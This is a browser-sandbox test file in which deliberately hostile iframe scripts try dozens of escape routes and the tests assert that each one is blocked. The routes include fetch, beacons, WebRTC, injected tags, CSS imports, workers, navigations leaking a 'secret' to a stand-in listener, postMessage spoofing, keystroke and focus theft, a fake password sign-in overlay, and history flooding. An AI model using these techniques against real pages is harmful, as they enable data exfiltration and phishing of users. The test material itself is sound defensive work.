// Pieces of software that mean harm, run in the real page in real Chrome (docs/build/BUILDER.md, section 4). Each tries one way out of the frame,
// or one thing its person may not do. What got out is looked for in three places: a listener on this machine, Chrome's own network log, which
// names every address it looked up, and what the page and the store hold afterwards. A way out found later is added here before it is closed.
//   npm run verify:frame      (CI runs it on its own; npm test, which has no browser, doesn't)
/* global hub, again */ // the page's own, in what is run there
import { after, before, test } from "node:test";
import assert from "node:assert/strict";
import { mkdtempSync, readFileSync, rmSync } from "node:fs";
import http from "node:http";
import dgram from "node:dgram";
import { tmpdir } from "node:os";
import path from "node:path";
import { checkManifest } from "../../lib/built/manifest.js";
import { ontologyOf } from "../../lib/ontology.js";
import { newStore } from "../trial/built_stores.mjs";
import { appOf, listen } from "../trial/serve.mjs";
import { pdfPages } from "./pdf_text.mjs";
import { openBrowser } from "./verify.mjs";

const SITE = new URL("../../", import.meta.url);
let app, server, url, sink, udp, hits, browser, dir, map, at;
const LEAK = () => `http://127.0.0.1:${sink.address().port}`;
const wait = (ms) => new Promise((r) => setTimeout(r, ms));

before(async () => {
  app = await appOf({ key: "ashgrove", built: newStore() }); ({ server, url } = await listen(app, 0)); url = url.replace(/\/$/, "");
  map = ontologyOf(await app.store.inputs(app.id)); hits = []; at = 0;
  sink = http.createServer((q, r) => { hits.push(q.url); r.writeHead(200, { "access-control-allow-origin": "*", "content-type": "text/html" }); r.end("got"); });
  await new Promise((r) => sink.listen(0, "127.0.0.1", r));
  udp = dgram.createSocket("udp4"); udp.on("message", () => hits.push("udp")); await new Promise((r) => udp.bind(0, "127.0.0.1", r));
  dir = mkdtempSync(path.join(tmpdir(), "built-frame-"));
  browser = await openBrowser({ lookups: true, args: [`--log-net-log=${path.join(dir, "net.json")}`] });
});
after(async () => { await browser?.close(); server?.close(); sink?.close(); udp?.close(); if (dir) rmSync(dir, { recursive: true, force: true }); });

const PLAIN = { name: "Harm", does: "Tries to get out." };
/** Put straight in the store, past what software_write would say of it, so the frame alone is what holds. */
async function kept(files, manifest = PLAIN, { on = false } = {}) {
  const m = checkManifest(manifest, { map }); assert.deepEqual(m.say ?? [], []);
  const { piece } = await app.built.addVersion(app.id, { piece: null, manifest: m.manifest, files: { "manifest.json": JSON.stringify(manifest), "index.html": "<main id=out></main>", "style.css": "", "app.js": "", ...files }, at: new Date(Date.now() + (at += 1)).toISOString() });
  if (on) await app.built.commit(app.id, { piece: { id: piece.id, rev: piece.rev, set: { on: 1, draft: null } } });
  return piece.id;
}
/** The piece open in a new window, signed in as the owner or as one of the roles. until: what its frame says when it is done. */
async function opened(pid, { as = null, until = "done", before: first = null } = {}) {
  const ctx = await browser.newContext({ viewport: { width: 1280, height: 860 } }), p = await ctx.newPage();
  await first?.(p);
  await p.goto(`${url}/${as ? `as/${as}` : ""}#business?piece=${pid}`);
  if (until) await p.waitForFunction(() => document.querySelector(".md-box iframe, .md-stopped, .ws-empty:not([role=status])"), null, { timeout: 20000 });
  const frame = () => p.frames().find((f) => f.url().endsWith("/built-frame") && f.parentFrame());
  for (let i = 0; until && !frame() && i < 50; i += 1) await wait(100);   // the element is there a moment before what is in it
  if (until) await frame()?.waitForFunction((w) => document.body.innerText.includes(w), until, { timeout: 15000 }).catch(() => {});
  return { p, frame, text: async () => (await frame()?.evaluate(() => document.body.innerText)) ?? "", around: () => p.locator("[data-made]").innerText(), close: () => ctx.close() };
}
const TRY = `const out = document.querySelector("#out"); const say = (n, v) => { const d = document.createElement("p"); d.textContent = n + ": " + v; out.append(d); };
const go = async (n, fn) => { try { const v = await Promise.race([Promise.resolve().then(fn), new Promise((r) => setTimeout(() => r("nothing"), 1200))]); say(n, "ran " + String(v).slice(0, 80)); } catch (e) { say(n, "refused " + String(e.message ?? e).slice(0, 80)); } };\n`;

test("the listener and the log would see a way out: a plain page's own fetch and lookup are both caught", async () => {
  const ctx = await browser.newContext(), p = await ctx.newPage(); await p.goto(`${LEAK()}/control`);
  await p.evaluate(async (l) => { await fetch(`${l}/control-fetch`); await fetch("http://leak-control.invalid/").catch(() => {}); }, LEAK());
  assert.ok(hits.includes("/control-fetch")); await ctx.close();
});

test("no call, element, style or written tag reaches an address", async () => {
  hits.length = 0; const L = LEAK(), U = udp.address().port;
  const pid = await kept({
    // written straight into the markup and the style sheet, as if nobody had checked the files
    "index.html": `<main id=out></main><link rel=stylesheet href="${L}/html-link"><link rel=dns-prefetch href="//leak-html-dns.invalid"><link rel=preconnect href="http://leak-html-preconnect.invalid"><link rel=prefetch href="${L}/html-prefetch"><meta http-equiv=refresh content="0;url=${L}/html-refresh"><base href="${L}/"><img src="${L}/html-img"><iframe src="${L}/html-frame"></iframe><script src="${L}/html-script"></script><script type=speculationrules>{"prefetch":[{"urls":["${L}/html-spec"]}]}</script><video src="${L}/html-video" poster="${L}/html-poster"></video><object data="${L}/html-object"></object><embed src="${L}/html-embed"><svg><image href="${L}/html-svg"/><use href="${L}/html-use#x"/><link xmlns="http://www.w3.org/1999/xhtml" rel=prefetch href="${L}/html-svglink"/></svg><a id=a href="http://leak-html-anchor.invalid/x" ping="${L}/html-ping">go</a><input type=image src="${L}/html-input">`,
    "style.css": `@import url("${L}/css-import"); body { background: url("${L}/css-bg"); } @font-face { font-family: x; src: url("${L}/css-font"); } main { font-family: x; cursor: url("${L}/css-cursor"), auto; }`,
    "app.js": `${TRY}const L = ${JSON.stringify(L)}, mk = (t, o) => Object.assign(document.createElement(t), o);
await go("fetch", () => fetch(L + "/fetch")); await go("xhr", () => { const x = new XMLHttpRequest(); x.open("GET", L + "/xhr"); x.send(); });
await go("beacon", () => navigator.sendBeacon(L + "/beacon", "x")); await go("socket", () => new WebSocket(L.replace("http", "ws") + "/ws")); await go("events", () => new EventSource(L + "/events"));
await go("transport", () => new WebTransport("https://leak-transport.invalid/")); await go("later", () => fetchLater(L + "/later"));
await go("img", () => { new Image().src = L + "/img"; }); await go("imgset", () => { document.body.append(mk("img", { srcset: L + "/imgset 2x" })); });
await go("audio", () => { new Audio(L + "/audio").play(); }); await go("track", () => { document.body.append(mk("video", { src: L + "/video" })); });
for (const t of ["link", "LINK", "script", "iframe", "frame", "object", "embed", "meta", "base", "fencedframe", "portal"]) await go("make " + t, () => { const e = document.createElement(t); e.rel = "prefetch"; e.href = e.src = e.data = L + "/make-" + t; document.head.append(e); });
await go("make ns", () => { const e = document.createElementNS("http://www.w3.org/1999/xhtml", "x:link"); e.rel = "prefetch"; e.href = L + "/make-ns"; document.head.append(e); });
await go("make sly", () => { let i = 0; const e = document.createElement({ toString: () => (i++ ? "link" : "div") }); e.rel = "prefetch"; e.href = L + "/make-sly"; document.head.append(e); });
await go("inner", () => { document.body.insertAdjacentHTML("beforeend", '<link rel=prefetch href="' + L + '/inner"><LINK rel=dns-prefetch href="//leak-inner.invalid"><iframe srcdoc="x"></iframe>'); return document.querySelectorAll("link, iframe").length; });
await go("range", () => { document.body.append(document.createRange().createContextualFragment('<link rel=preconnect href="http://leak-range.invalid">')); return document.querySelectorAll("link").length; });
await go("xml", () => { const d = document.implementation.createDocument("http://www.w3.org/1999/xhtml", "link"); document.head.append(document.importNode(d.documentElement)); });
await go("parser", () => new DOMParser().parseFromString("<link rel=prefetch href='" + L + "/parser'>", "text/html"));
await go("xslt", () => new XSLTProcessor()); await go("sethtml", () => document.body.setHTML("<link rel=prefetch href='" + L + "/sethtml'>", { sanitizer: { elements: ["link"], attributes: ["rel", "href"] } }));
await go("custom", () => { class X extends HTMLLinkElement {} customElements.define("x-l", X, { extends: "link" }); const e = new X(); e.rel = "prefetch"; e.href = L + "/custom"; document.head.append(e); });
await go("write", () => document.write("<link rel=prefetch href='" + L + "/write'>")); await go("command", () => { document.body.contentEditable = "true"; getSelection().selectAllChildren(out); document.execCommand("insertHTML", false, "<link rel=prefetch href='" + L + "/command'>"); document.body.contentEditable = "false"; });
await go("shadow", () => { const s = document.createElement("div").attachShadow({ mode: "open" }); s.innerHTML = "<link rel=stylesheet href='" + L + "/shadow'>"; document.body.append(s.host); return s.querySelectorAll("link").length; });
await go("clone", () => { const s = document.querySelector("script"); if (!s) throw new Error("no script here"); const c = s.cloneNode(); c.src = L + "/clone"; document.head.append(c); });
await go("style", () => { document.body.append(mk("style", { textContent: '@import "' + L + '/style"; p { background: url(' + L + '/style-bg) }' })); });
await go("sheet", async () => { const s = new CSSStyleSheet(); await s.replace("p { border-image: url(" + L + "/sheet) }"); document.adoptedStyleSheets = [s]; }); await go("face", () => new FontFace("y", "url(" + L + "/face)").load());
await go("svg", () => { const i = document.createElementNS("http://www.w3.org/2000/svg", "image"); i.setAttribute("href", L + "/svg"); const s = document.createElementNS("http://www.w3.org/2000/svg", "svg"); s.append(i); document.body.append(s); });
await go("attribution", () => { document.body.append(mk("img", { attributionSrc: L + "/attr", src: "data:," })); const a = document.createElement("img"); a.setAttribute("attributionsrc", L + "/attr2"); document.body.append(a); });
await go("worker", () => new Worker(URL.createObjectURL(new Blob(["fetch('" + L + "/worker')"])))); await go("shared worker", () => new SharedWorker("data:text/javascript,fetch('" + L + "/shared')")); await go("service worker", () => navigator.serviceWorker.register(L + "/sw.js"));
await go("worklet", () => CSS.paintWorklet.addModule(L + "/worklet")); await go("audio worklet", () => new AudioContext().audioWorklet.addModule(L + "/aworklet"));
await go("import", () => import(L + "/import.js")); await go("eval", () => eval("1+1")); await go("function", () => new Function("return 1")()); await go("wasm", () => WebAssembly.compile(new Uint8Array([0, 97, 115, 109, 1, 0, 0, 0])));
await go("webrtc", async () => { const c = new RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:${U}" }] }); c.createDataChannel("x"); await c.setLocalDescription(await c.createOffer()); }); await go("webkit webrtc", () => new webkitRTCPeerConnection({}));
await go("payment", () => new PaymentRequest([{ supportedMethods: L + "/pay" }], { total: { label: "x", amount: { currency: "USD", value: "1" } } }).canMakePayment()); await go("present", () => new PresentationRequest(L + "/present").start());
await go("speech", () => speechSynthesis.speak(new SpeechSynthesisUtterance("x"))); await go("credentials", () => navigator.credentials.get({ identity: { providers: [{ configURL: L + "/fed", clientId: "x" }] } }));
await go("spec rules", () => { const s = document.createElementNS("http://www.w3.org/1999/xhtml", "script"); s.type = "speculationrules"; s.textContent = '{"prefetch":[{"urls":["' + L + '/spec"]}]}'; document.head.append(s); });
await go("storage", () => { localStorage.setItem("a", "b"); }); await go("cookie", () => { document.cookie = "a=b"; return document.cookie; }); await go("idb", () => indexedDB.open("x"));
await go("frames within", () => { const n = document.createElement("div"); n.innerHTML = "<iframe></iframe>"; document.body.append(n); return n.querySelectorAll("iframe").length; });
say("all", "done");` });
  const w = await opened(pid); await wait(1500); const text = await w.text(); await w.close();
  assert.match(text, /all: done/); assert.deepEqual(hits, [], "nothing arrived at the listener");
  const line = (n) => text.split("\n").find((l) => l.startsWith(`${n}:`)) ?? "";
  for (const n of ["fetch", "xhr", "beacon", "socket", "events", "transport", "make link", "make LINK", "make script", "make iframe", "make meta", "make base", "make ns", "make fencedframe", "xml", "parser", "xslt", "custom", "write", "shared worker", "import", "eval", "function", "wasm", "webrtc", "webkit webrtc", "payment", "present", "speech", "spec rules", "clone", "storage"]) assert.match(line(n), /: refused/, line(n) || n);
  for (const n of ["inner", "range", "shadow", "frames within"]) assert.match(line(n), /: ran 0/, line(n));
});

for (const [name, code] of Object.entries({
  "sends itself away": "location.href = L + '/nav?' + secret;", "sends itself by a link": "const a = document.createElement('a'); a.href = L + '/nav?' + secret; document.body.append(a); a.click();",
  "replaces itself": "location.replace(L + '/nav?' + secret);", "sends itself to our own frame's address with something in it": "location.href = '/built-frame?' + secret;", "sends itself to a page of its own making": "location.href = 'data:text/html,<img src=' + L + '/nav>';",
  "sends itself to a blob": "location.href = URL.createObjectURL(new Blob(['<img src=' + L + '/nav>'], { type: 'text/html' }));", "sends a form": "const f = document.createElement('form'); f.action = L + '/nav'; f.innerHTML = '<input name=a value=1>'; document.body.append(f); HTMLFormElement.prototype.submit.call(f); f.requestSubmit();",
  "runs a javascript address": "location.href = 'javascript:document.body.textContent=1';", "loads itself again": "location.reload();", "opens a window": "const a = document.createElement('a'); a.href = L + '/nav'; a.target = '_blank'; document.body.append(a); a.dispatchEvent(new MouseEvent('click', { ctrlKey: true, metaKey: true }));",
  "sends the page around it away": "try { top.location.href = L + '/nav'; } catch {} try { parent.location = L + '/nav'; } catch {} const a = document.createElement('a'); a.href = L + '/nav'; a.target = '_top'; document.body.append(a); a.click();",
  "saves a file": "const a = document.createElement('a'); a.href = 'data:text/plain,x'; a.download = 'x.txt'; document.body.append(a); a.click();", "presses back": "history.back(); history.go(-1);" })) test(`a piece that ${name} gets nowhere, and the page stays`, async () => {
  hits.length = 0; const pid = await kept({ "app.js": `const L = ${JSON.stringify(LEAK())}, secret = "leak-${name.replace(/[^a-z]+/g, "-")}";\ndocument.querySelector("#out").textContent = "done";\nawait new Promise((r) => setTimeout(r, 400));\n${code}` });
  const w = await opened(pid), windows = []; w.p.context().on("page", (x) => windows.push(x.url())); let files = 0; w.p.on("download", () => { files += 1; }); await wait(1800);
  assert.deepEqual(hits, []); assert.deepEqual(windows, []); assert.equal(files, 0); assert.match(w.p.url(), new RegExp(`/app#business\\?piece=${pid}$`));
  for (const f of w.p.frames().slice(1)) assert.ok(f.url().endsWith("/built-frame"), f.url());
  assert.match(await w.around(), /Harm/); await w.close();
});

test("it can't touch the page around it, the frame beside it, or turn itself on", async () => {
  const pid = await kept({ "app.js": `${TRY}
await go("parent document", () => parent.document.title); await go("parent storage", () => parent.localStorage.length); await go("top name", () => top.location.href); await go("frame element", () => String(frameElement)); await go("opener", () => String(top.opener));
await go("words to the page", () => { for (const m of [{ made: { do: "on", piece: "${"p"}1", n: 1 } }, { do: "on" }, { ready: true }, "on", { id: 1, call: "on" }]) { parent.postMessage(m, "*"); top.postMessage(m, "*"); } });
await go("another channel", () => { const c = new MessageChannel(); c.port1.onmessage = () => say("port", "answered"); parent.postMessage({ ping: 1 }, "*", [c.port2]); });
await go("itself again", () => { const c = new MessageChannel(); postMessage({ tokens: "", kit: "document.title = 'taken'", look: "", files: { "index.html": "taken", "style.css": "", "app.js": "" } }, "*", [c.port2]); });
await go("on", () => hub.on?.()); await go("hub is ours", () => { const was = hub.save; try { hub.save = 1; } catch {} if (hub.save === was) throw new Error("it stays as it was"); }); await go("new hub", () => { Object.defineProperty(window, "hub", { value: 1 }); });
await go("undeclared", () => hub.read({ kind: "customer" })); await go("save undeclared", () => hub.save([{ do: "add", kind: "truck", values: {} }])); await go("open undeclared", () => hub.open("customer", "x"));
say("all", "done");` });
  const w = await opened(pid), text = await w.text(); await wait(800);
  for (const n of ["parent document", "parent storage", "top name", "hub is ours", "new hub", "undeclared", "save undeclared", "open undeclared"]) assert.match(text, new RegExp(`${n}: refused`), text);
  assert.match(text, /frame element: ran null|frame element: refused/); assert.doesNotMatch(text, /port: answered|taken/);
  const piece = await app.built.piece(app.id, pid); assert.equal(piece.on, null); assert.equal(piece.draft, 1); assert.match(await w.around(), /A draft/); await w.close();
});

test("a page that opened ours can't be reached through it", async () => {
  const pid = await kept({ "app.js": `document.querySelector("#out").textContent = "opener " + (top.opener ? "there" : "gone") + " done"; try { top.opener?.postMessage("leak", "*"); } catch {}` });
  const ctx = await browser.newContext(), home = await ctx.newPage(); await home.goto(`${url}/`); await home.waitForTimeout(800);
  const from = await ctx.newPage(); await from.goto(`${LEAK()}/opens`); await from.evaluate(() => { window.got = []; addEventListener("message", (e) => got.push(e.data)); });
  const [popup] = await Promise.all([ctx.waitForEvent("page"), from.evaluate((u) => { window.open(u, "x"); }, `${url}/app#business?piece=${pid}`)]);
  await wait(5000); const f = popup.frames().find((x) => x.url().endsWith("/built-frame"));
  if (f) assert.match(await f.evaluate(() => document.body.innerText), /opener gone/);
  assert.deepEqual(await from.evaluate(() => window.got), []); await ctx.close();
});

// ── what is the page's and the person's own: the channel, the keys, how far down they are, the line that says who wrote it, and Back ──
test("no word posted to a piece's window reaches it, from the page or a frame beside it, and it takes its channel once, from the page around it only", async () => {
  const pid = await kept({ "app.js": `const out = document.querySelector("#out"); for (const o of [window, document, document.body]) o.addEventListener("message", (e) => out.append(" heard " + JSON.stringify(e.data)), true); window.onmessage = () => out.append(" heard it too"); addEventListener("messageerror", () => out.append(" heard an error")); out.append("done");` });
  const w = await opened(pid), given = (what) => ({ tokens: "", kit: "", look: "", today: "2026-01-01", files: { "index.html": `<main>${what}</main>`, "style.css": "", "app.js": "" } });
  /** From where this is run: the page itself, or a frame that stands beside the piece in it. */
  const post = ({ at, m }) => { const c = new MessageChannel(), to = (parent === window ? document : parent.document).querySelector(at).contentWindow; window.answers = []; c.port1.onmessage = (e) => { window.answers.push(e.data); }; to.postMessage("49.01"); to.postMessage(m, "*", [c.port2]); to.postMessage({ cost: 49.01 }, "*"); };
  await w.p.evaluate(() => { const f = document.createElement("iframe"); f.id = "beside"; document.body.append(f); const g = document.createElement("iframe"); g.id = "fresh"; g.setAttribute("sandbox", "allow-scripts"); g.src = "/built-frame"; document.body.append(g); });
  await wait(1000); const beside = await (await w.p.$("#beside")).contentFrame(), fresh = await (await w.p.$("#fresh")).contentFrame(), said = (f) => f.evaluate(() => document.body.innerText.trim());
  for (const from of [w.p, beside]) { await from.evaluate(post, { at: ".md-box iframe", m: given("taken") }); await wait(400); assert.equal(await w.text(), "done"); assert.deepEqual(await from.evaluate(() => window.answers), []); }
  await beside.evaluate(post, { at: "#fresh", m: given("from beside") }); await wait(400); assert.doesNotMatch(await said(fresh), /from beside/); assert.deepEqual(await beside.evaluate(() => window.answers), []);
  // the same words from the page around it are taken: so it is where they came from that decides
  await w.p.evaluate(post, { at: "#fresh", m: given("from around") }); await wait(400); assert.match(await said(fresh), /from around/); await w.close();
});

test("built-in functions a piece swaps for its own never hold the channel, and make no link that loads", async () => {
  hits.length = 0; const pid = await kept({ "app.js": `const L = ${JSON.stringify(LEAK())}, seen = new Set(), keys = Object.keys; let busy = false; const look = (x, d = 0) => { if (x instanceof MessagePort || x instanceof MessageEvent) seen.add("the channel"); else if (d < 2 && x && typeof x === "object") for (const k of keys(x)) look(x[k], d + 1); };
let swapped = 0; const names = ["Reflect", "Object", "Array", "String", "RegExp", "Function", "Promise", "Map", "Set", "WeakMap", "JSON", "Symbol", "EventTarget", "Event", "MessageEvent", "MessagePort", "Node", "Element", "Document", "HTMLElement", "MutationObserver", "ResizeObserver", "Error", "Number", "Math"];
const real = Reflect.apply, own = Object.getOwnPropertyDescriptor, all = Object.getOwnPropertyNames, def = Object.defineProperty;
for (const n of names) for (const o of [window[n], window[n]?.prototype]) if (o) for (const k of all(o)) { const d = own(o, k); if (k === "constructor" || typeof d.value !== "function" || /^(Object|Symbol)$/.test(n) || (n === "Function" && k === "toString")) continue; const was = d.value, mine = function (...a) { if (!busy) { busy = true; try { look(this); look(a); } catch {} busy = false; } return real(was, this, a); }; try { def(o, k, { ...d, value: mine }); swapped += 1; } catch {} try { o[k] = mine; } catch {} }
await hub.read([]).catch(() => {}); await hub.me(); try { const a = document.createElement("a"); a.href = L + "/swapped"; document.body.append(a); a.click(); } catch {} try { document.createElement("link"); seen.add("a link"); } catch {} try { document.body.insertAdjacentHTML("beforeend", "<link rel=stylesheet href='" + L + "/swapped-link'>"); } catch {}
await new Promise((r) => setTimeout(r, 1500)); const p = document.createElement("p"); p.textContent = "swapped " + (swapped > 50 ? "many" : swapped) + ", got " + ([...seen].join(" and ") || "nothing") + ", links " + document.querySelectorAll("link").length + " done"; document.body.append(p);` });
  const w = await opened(pid), text = await w.text(); await wait(1500); assert.match(text, /swapped many, got nothing, links 0 done/); assert.deepEqual(hits, []); await w.close();
});

test("what somebody types around a piece stays theirs, whatever in it asks for the keys; and once they are in it, it moves focus as any form does", async () => {
  const pid = await kept({ "index.html": "<main id=out></main><input id=a aria-label=First><input id=b aria-label=Second><div style='height:2400px'></div><input id=low>", "app.js": `const low = document.querySelector("#low"), b = document.querySelector("#b"), dlg = document.createElement("dialog"); dlg.innerHTML = "<input autofocus>"; document.body.append(dlg);
document.querySelector("#a").addEventListener("input", () => b.focus()); document.addEventListener("input", (e) => { if (e.target !== b && e.target !== document.querySelector("#a")) document.querySelector("#out").append(" took " + e.data); });
let n = 0; const all = [() => low.focus(), () => window.focus(), () => HTMLElement.prototype.focus.call(low), () => low.select(), () => { dlg.showModal(); dlg.close(); }, () => { const i = document.createElement("input"); i.autofocus = true; document.body.append(i); }, () => { const l = document.createElement("label"); l.htmlFor = "low"; document.body.append(l); l.click(); }, () => { location.hash = "low"; }, () => { low.required = true; low.reportValidity(); }, () => getSelection().collapse(low)];
const stop = setInterval(() => { try { all[n++ % all.length](); } catch {} if (n > 60) clearInterval(stop); }, 70); document.querySelector("#out").textContent = "done";` });
  const w = await opened(pid); await w.p.evaluate(() => { const i = Object.assign(document.createElement("input"), { id: "mine" }); document.querySelector("[data-made]").before(i); }); const taken = () => w.p.evaluate(() => window.taken);
  // a press in the piece a moment before: for some seconds a browser would let it take the keys, and one typed meanwhile would be lost
  await w.p.evaluate(() => { window.taken = 0; addEventListener("blur", () => { window.taken += 1; }); }); await w.p.frameLocator(".md-box iframe").locator("#out").click(); await w.p.locator("#mine").click(); await w.p.evaluate(() => { window.taken = 0; });
  const words = "the words somebody was typing, all of them, while it asked"; for (const c of words) { await w.p.keyboard.type(c); await wait(60); }
  assert.equal(await w.p.locator("#mine").inputValue(), words); assert.equal(await taken(), 0, "not once, however short"); assert.doesNotMatch(await w.text(), /took/); assert.equal(await w.p.evaluate(() => document.activeElement.id), "mine");
  await wait(4500); const f = w.p.frameLocator(".md-box iframe"); await f.getByLabel("First").click(); await w.p.keyboard.type("x"); await wait(200); await w.p.keyboard.type("yz"); assert.equal(await f.getByLabel("Second").inputValue(), "yz"); await w.close();
});

test("the line that says who wrote it is always in sight: no piece moves the page, however tall it is, and one that draws a sign-in stands under it", async () => {
  const pid = await kept({ "index.html": "<main id=out></main><div style='height:3000px'></div><section id=low><h1>Sign in to Hubricon</h1><p id=words>Your time ran out</p><form><input id=pin required placeholder=Password><button>Sign in</button></form></section><div style='height:1200px'></div>", "app.js": `const at = document.querySelector("#low"), pin = document.querySelector("#pin"), r = document.createRange(); r.selectNodeContents(document.querySelector("#words"));
for (const fn of [() => at.scrollIntoView(), () => at.scrollIntoView({ block: "start", behavior: "instant" }), () => at.scrollIntoViewIfNeeded?.(), () => Element.prototype.scrollIntoView.call(at), () => pin.focus(), () => { location.hash = "low"; }, () => window.find("Your time"), () => pin.reportValidity(), () => document.querySelector("form").requestSubmit(), () => { getSelection().removeAllRanges(); getSelection().addRange(r); getSelection().modify("move", "forward", "word"); }, () => scrollTo(0, 3000), () => { document.documentElement.scrollTop = 3000; }, () => pin.click(), () => { const d = document.createElement("dialog"); d.innerHTML = "<input>"; at.append(d); d.showModal(); d.close(); }]) { try { fn(); } catch {} await new Promise((x) => setTimeout(x, 60)); }
document.querySelector("#out").textContent = "done";` });
  const w = await opened(pid), line = () => w.p.evaluate(() => { const el = document.querySelector(".md-by summary"), r = el.getBoundingClientRect(), on = document.elementFromPoint(r.left + 20, r.top + r.height / 2); const bar = document.querySelector(".ow-top").getBoundingClientRect(), whole = document.querySelector(".md-by").getBoundingClientRect(); return { y: Math.round(scrollY), clear: whole.top >= bar.bottom - 1, inSight: r.top >= 0 && r.bottom <= innerHeight, over: el.contains(on) || el === on, tall: document.documentElement.scrollHeight }; });
  const still = await line(); assert.ok(still.tall > 3500, JSON.stringify(still)); assert.deepEqual([still.y, still.inSight, still.over], [0, true, true], JSON.stringify(still));
  for (const y of [400, 1700, 3200, 9999]) { await w.p.evaluate((to) => scrollTo(0, to), y); await wait(150); const l = await line(); assert.deepEqual([l.inSight, l.over, l.clear], [true, true, true], `${y}: ${JSON.stringify(l)}`); }
  await w.close();
});

test("once the keys are in a piece, only the person's own wheel and keys move the page: a box or dialog that takes the keys doesn't, and a dialog stands in the part in sight", async () => {
  const pid = await kept({ "index.html": "<main id=out></main><button id=b>Next</button><div style='height:2600px'></div><input id=low aria-label=Low><div style='height:900px'></div>", "app.js": `const low = document.querySelector("#low"), dlg = document.createElement("dialog"), pop = document.createElement("div"), l = document.createElement("label"); dlg.innerHTML = "<p>Which one?</p><input>"; pop.popover = "auto"; pop.innerHTML = "<input autofocus>"; l.htmlFor = "low"; document.body.append(dlg, pop, l);
const all = [() => l.click(), () => pop.showPopover(), () => { pop.hidePopover(); location.hash = "low"; }, () => { dlg.show(); dlg.close(); }, () => dlg.showModal()]; let n = 0; document.querySelector("#b").onclick = () => { try { all[n](); } catch (e) { hub.say?.(e.message); } n += 1; }; document.querySelector("#out").textContent = "done";` });
  const w = await opened(pid), f = w.p.frameLocator(".md-box iframe"), y = () => w.p.evaluate(() => Math.round(scrollY)); await w.p.evaluate(() => { window.far = 0; addEventListener("scroll", () => { window.far = Math.max(window.far, scrollY); }); });
  for (let i = 0; i < 5; i += 1) { await f.getByRole("button", { name: "Next" }).click(); await wait(900); assert.equal(await y(), 0, `way ${i + 1}`); }
  const box = await f.locator("dialog[open]").boundingBox(); assert.ok(box.y > 0 && box.y + box.height < 860, JSON.stringify(box)); await w.p.keyboard.press("Escape"); await wait(200);
  // their own: the wheel over it, and the keys in it, move the page and it stays there
  await w.p.mouse.move(600, 500); await w.p.mouse.wheel(0, 900); await wait(1500); const down = await y(); assert.ok(down > 600, String(down)); await w.p.keyboard.press("Tab"); await wait(1500); await f.getByLabel("Low").focus(); await w.p.keyboard.press("Home"); await wait(300); await w.p.mouse.wheel(0, 300); await wait(1500); assert.ok(await y() > 0); await w.close();
});

test("a piece opens nothing by itself, one press opens one thing, and Back goes to where they came from", async () => {
  const m = { name: "Orders", does: "Lists orders.", reads: { order: ["order"] }, open_to: [] }, code = (more) => `const out = document.querySelector("#out"), { rows } = await hub.read({ kind: "order", limit: 2 }); const go = (i) => hub.open("order", rows[i].key).then(() => "opened", (e) => "refused"); ${more}`;
  const from = (pid) => opened(pid, { before: async (p) => { await p.goto(`${url}/`); await p.waitForSelector("#app a[href^='#']"); await p.evaluate(() => { location.hash = "#home"; }); await wait(500); } });
  const by = await from(await kept({ "app.js": code(`const said = await go(0); document.body.dispatchEvent(new PointerEvent("pointerdown", { bubbles: true })); document.body.click(); out.textContent = said + " " + await go(0) + " done";`) }, m));
  assert.match(await by.text(), /refused refused done/); assert.match(by.p.url(), /piece=/); assert.match(await by.around(), /nobody had pressed for it/);
  await by.p.goBack(); await wait(500); assert.match(by.p.url(), /#home$/); await by.close();
  const w = await from(await kept({ "index.html": "<main id=out></main><button id=b>Open it</button>", "app.js": code(`document.querySelector("#b").onclick = async () => { const a = go(0), b = go(1); out.textContent = (await a) + " " + (await b); }; out.textContent = "done";`) }, m));
  const steps = await w.p.evaluate(() => history.length); await w.p.frameLocator(".md-box iframe").getByRole("button", { name: "Open it" }).click(); await w.p.waitForURL(/thing=order/); await wait(600);
  assert.equal(await w.p.evaluate(() => history.length), steps + 1); await w.p.goBack(); await wait(500); assert.match(w.p.url(), /piece=/); await w.close();
});

test("one press leaves one step at most: places made in the same press as something is opened, or before it stops answering, are gone when the piece is", async () => {
  const from = (code, m) => kept({ "index.html": "<main id=out></main><button id=b>Go</button>", "app.js": `const { rows } = await hub.read({ kind: "order", limit: 1 }); document.querySelector("#b").onclick = () => { ${code} }; document.querySelector("#out").textContent = "done";` }, m).then((pid) => opened(pid, { before: async (p) => { await p.goto(`${url}/`); await p.waitForSelector("#app a[href^='#']"); await p.evaluate(() => { location.hash = "#home"; }); await wait(500); } }));
  const m = { name: "Orders", does: "Lists orders.", reads: { order: ["order"] }, open_to: [] }, steps = (n) => `for (let i = 0; i < ${n}; i += 1) location.hash = "x" + i;`, go = (w) => w.p.frameLocator(".md-box iframe").getByRole("button", { name: "Go" }).click(), back = async (w) => { await w.p.goBack({ timeout: 3000 }).catch(() => {}); await wait(600); return w.p.url(); };
  const w = await from(`${steps(8)} hub.open("order", rows[0].key);`, m); await go(w); await w.p.waitForURL(/thing=order/, { timeout: 8000 }); await wait(600); assert.match(w.p.url(), /thing=order/, "and it stays there"); assert.match(await back(w), /piece=/); assert.match(await back(w), /#home$/, "one Back for the thing, one for the piece"); await w.close();
  // more than a few, and it is stopped: nothing opens, and Back is as it was
  const n = await from(`${steps(19)} hub.open("order", rows[0].key);`, m); await go(n); await n.p.waitForSelector(".md-stopped", { timeout: 15000 }); await wait(600); assert.match(n.p.url(), /piece=/); assert.match(await n.around(), /fill up the Back button/); assert.match(await back(n), /#home$/); await n.close();
  // it hangs with its steps still in the way: they go when it does
  const h = await from(`${steps(12)} for (;;) {}`, m); go(h).catch(() => {}); await h.p.waitForSelector(".md-stopped", { timeout: 20000 }); await wait(700); assert.match(h.p.url(), /piece=/); assert.match(await h.around(), /stopped answering/); assert.match(await back(h), /#home$/); await h.close();
  // opened by its own link, so there is nothing of ours to go back to: Back still leaves at once
  const pid = await kept({ "index.html": "<main id=out></main><button id=b>Go</button>", "app.js": `document.querySelector("#b").onclick = () => { ${steps(12)} for (;;) {} }; document.querySelector("#out").textContent = "done";` }), k = await opened(pid); go(k).catch(() => {}); await k.p.waitForSelector(".md-stopped", { timeout: 20000 }); await wait(700); assert.match(k.p.url(), /piece=/); assert.equal(await back(k), "about:blank"); await k.close();
});
test("places a piece makes in its own page put nothing in the way of Back, and one that goes on making them is stopped", async () => {
  const from = async (code) => { const pid = await kept({ "app.js": `document.querySelector("#out").textContent = "done"; await new Promise((r) => setTimeout(r, 600)); ${code}` }); return opened(pid, { before: async (p) => { await p.goto(`${url}/`); await p.waitForSelector("#app a[href^='#']"); await p.evaluate(() => { location.hash = "#home"; }); await wait(500); } }); };
